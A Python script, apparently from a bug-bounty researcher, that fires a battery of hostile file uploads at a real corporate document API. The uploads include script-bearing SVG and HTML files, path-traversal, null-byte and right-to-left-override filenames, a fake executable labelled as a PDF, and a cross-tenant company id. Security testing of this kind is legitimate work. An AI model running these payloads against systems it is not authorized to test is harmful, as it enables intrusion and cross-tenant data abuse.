#!/usr/bin/env python3
"""Upload battery on /api/v3/client/client_documents (researcher's own account).
Baseline upload + security variants (filename traversal, SVG/HTML XSS, double ext,
content-type mismatch, null byte, missing fields). Each upload is small (<64KB).
Captures status + response + follow-up GET (download/content-type) evidence.
"""
import json, requests, time, uuid

HANDLE = "xxssrf"
UA = "Mozilla/5.0 SAQR-security-audit/1.0"
sess = json.load(open("secrets/ct-session-a.json"))
TOK = next(c["value"] for c in sess["cookies"] if c["name"] == "token")
BASE = "https://corporatetools.onlineaccount.net"
H = {"X-HackerOne-Handle": HANDLE, "User-Agent": UA, "Authorization": f"Bearer {TOK}"}
OUT = "runs/corporatetools/upload-battery.jsonl"

# own company id
r = requests.get(f"{BASE}/api/v3/client/companies", headers=H, timeout=20)
comp = r.json()["result"][0]
COMPANY_ID = comp["id"]
print("company:", comp["name"], COMPANY_ID)

PDF = b"%PDF-1.4\n%SAQR-test\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF"
SVG = b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert("saqr-svg")</script><text>saqr</text></svg>'
HTML = b"<html><body><script>alert('saqr-html')</script><p>saqr</p></body></html>"
EXE = b"MZ\x90\x00" + b"A" * 128 + b"\x00" * 256

def upload(name, content, ctype, doc_type="Operating Agreement", company_id=None, extra_fields=None):
    files = {"document": (name, content, ctype)}
    data = {"doc_type": doc_type, "company_id": company_id or COMPANY_ID}
    if extra_fields:
        data.update(extra_fields)
    t0 = time.time()
    r = requests.post(f"{BASE}/api/v3/client/client_documents", headers=H,
                      files=files, data=data, timeout=30)
    rec = {"test": name[:40], "status": r.status_code, "ms": int((time.time()-t0)*1000),
           "body": r.text[:600]}
    # follow-up: list docs to find the new record + its download metadata
    try:
        lr = requests.get(f"{BASE}/api/v3/client/client_documents", headers=H, timeout=20)
        docs = lr.json().get("result", []) if lr.status_code == 200 else []
        rec["list_status"] = lr.status_code
        rec["recent"] = [{k: d.get(k) for k in ("id", "doc_type", "title", "file_name", "content_type", "locked")} for d in docs[:3]]
    except Exception as e:
        rec["list_status"] = f"ERR {type(e).__name__}"
    with open(OUT, "a") as fh:
        fh.write(json.dumps(rec) + "\n")
    return rec

tests = [
    ("baseline.pdf", PDF, "application/pdf"),
    ("../../traversal.pdf", PDF, "application/pdf"),
    ("xss.svg", SVG, "image/svg+xml"),
    ("xss.html", HTML, "text/html"),
    ("double.pdf.html", HTML, "text/html"),
    ("mismatch.pdf", EXE, "application/pdf"),
    ("null%00byte.pdf", PDF, "application/pdf"),
    ("unicode\u202eFDP\u202d.pdf", PDF, "application/pdf"),
    ("no-doc-type.pdf", PDF, "application/pdf"),  # doc_type still sent; separate test below
]
for name, content, ct in tests:
    rec = upload(name, content, ct)
    print(f"{name:28s} -> {rec['status']} :: {rec['body'][:120]}")

# missing company_id + missing doc_type
r = requests.post(f"{BASE}/api/v3/client/client_documents", headers=H,
                  files={"document": ("nofields.pdf", PDF, "application/pdf")}, data={}, timeout=30)
print(f"no-fields                    -> {r.status_code} :: {r.text[:200]}")
with open(OUT, "a") as fh:
    fh.write(json.dumps({"test": "no-fields", "status": r.status_code, "body": r.text[:600]}) + "\n")

# foreign company_id (b@'s company id as company target) — cross-tenant upload attempt
r = requests.post(f"{BASE}/api/v3/client/client_documents", headers=H,
                  files={"document": ("cross.pdf", PDF, "application/pdf")},
                  data={"doc_type": "Operating Agreement", "company_id": "00000000-0000-0000-0000-000000000000"},
                  timeout=30)
print(f"cross-company-uuid           -> {r.status_code} :: {r.text[:200]}")
with open(OUT, "a") as fh:
    fh.write(json.dumps({"test": "cross-company-uuid", "status": r.status_code, "body": r.text[:600]}) + "\n")
print("\ndone ->", OUT)
